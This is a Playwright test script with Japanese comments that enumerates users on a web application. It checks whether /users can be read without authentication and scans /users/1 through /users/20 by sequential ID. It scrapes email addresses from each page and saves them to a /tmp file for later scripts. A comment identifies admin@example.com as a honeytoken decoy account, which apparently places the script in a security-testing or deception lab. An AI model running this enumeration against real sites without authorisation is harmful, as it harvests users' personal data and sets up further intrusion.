/**
 * ユーザー列挙
 * 認証なしで /users にアクセスし、IDを連番で総当たりする。
 * ブラウザで実際に閲覧することでJSレンダリング後のコンテンツも取得できる。
 */
import { test, expect } from '@playwright/test';
import * as fs from 'fs';

test.describe('ユーザー列挙', () => {

  test('ユーザー一覧を取得', async ({ page }) => {
    const resp = await page.goto('/users');
    if (resp?.status() !== 200) {
      console.log(`[-] /users: HTTP ${resp?.status()}`);
      return;
    }
    console.log('[!] ユーザー一覧が認証なしで取得できた');

    // ページ上のメールアドレスを抽出
    const text = await page.textContent('body') ?? '';
    const emails = [...text.matchAll(/[\w.+-]+@[\w.-]+\.\w{2,}/g)].map(m => m[0]);
    const unique = [...new Set(emails)];
    console.log(`[+] 発見メールアドレス: ${unique.join(', ')}`);
  });

  test('ID連番スキャン (1-20)', async ({ page }) => {
    const found: string[] = [];

    for (let id = 1; id <= 20; id++) {
      const resp = await page.goto(`/users/${id}`);
      if (resp?.status() === 200) {
        const text = await page.textContent('body') ?? '';
        const email = text.match(/[\w.+-]+@[\w.-]+\.\w{2,}/)?.[0] ?? '';
        console.log(`[+] ユーザー発見: id=${id} email=${email}`);
        found.push(`${id}:${email}`);

        // ハニートークン: admin@example.com（デフォルト認証情報未変更を模したデコイアカウント）
        if (email.includes('admin@example.com')) {
          console.log(`[!!!] ハニートークン発見: admin@example.com (id=${id})`);
        }
      }
      await page.waitForTimeout(300);
    }

    // 後続スクリプトのために保存
    fs.writeFileSync('/tmp/found_users.txt', found.join('\n'));
    console.log(`[+] ${found.length} ユーザー発見`);
  });
});
